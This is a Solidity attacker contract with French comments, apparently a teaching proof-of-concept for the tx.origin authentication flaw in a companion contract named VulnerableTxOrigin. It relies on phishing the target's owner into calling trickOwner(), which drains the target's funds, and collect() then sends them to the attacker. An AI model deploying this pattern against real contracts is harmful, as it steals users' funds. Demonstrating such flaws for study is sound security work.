// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

import {VulnerableTxOrigin} from "./VulnerableTxOrigin.sol";

/// @title Contrat piégé contre VulnerableTxOrigin
contract TxOriginAttacker {
    VulnerableTxOrigin public immutable target;
    address public immutable owner;

    constructor(VulnerableTxOrigin _target) {
        target = _target;
        owner = msg.sender;
    }

    /// @notice Le propriétaire de la cible est incité à appeler cette fonction (phishing).
    function trickOwner() external {
        target.withdrawTo(payable(address(this)));
    }

    /// @notice L'attaquant transfère le butin sur son propre compte.
    function collect() external {
        require(msg.sender == owner, "Not owner");

        (bool success,) = payable(owner).call{value: address(this).balance}("");
        require(success, "Transfer failed");
    }

    receive() external payable {}
}
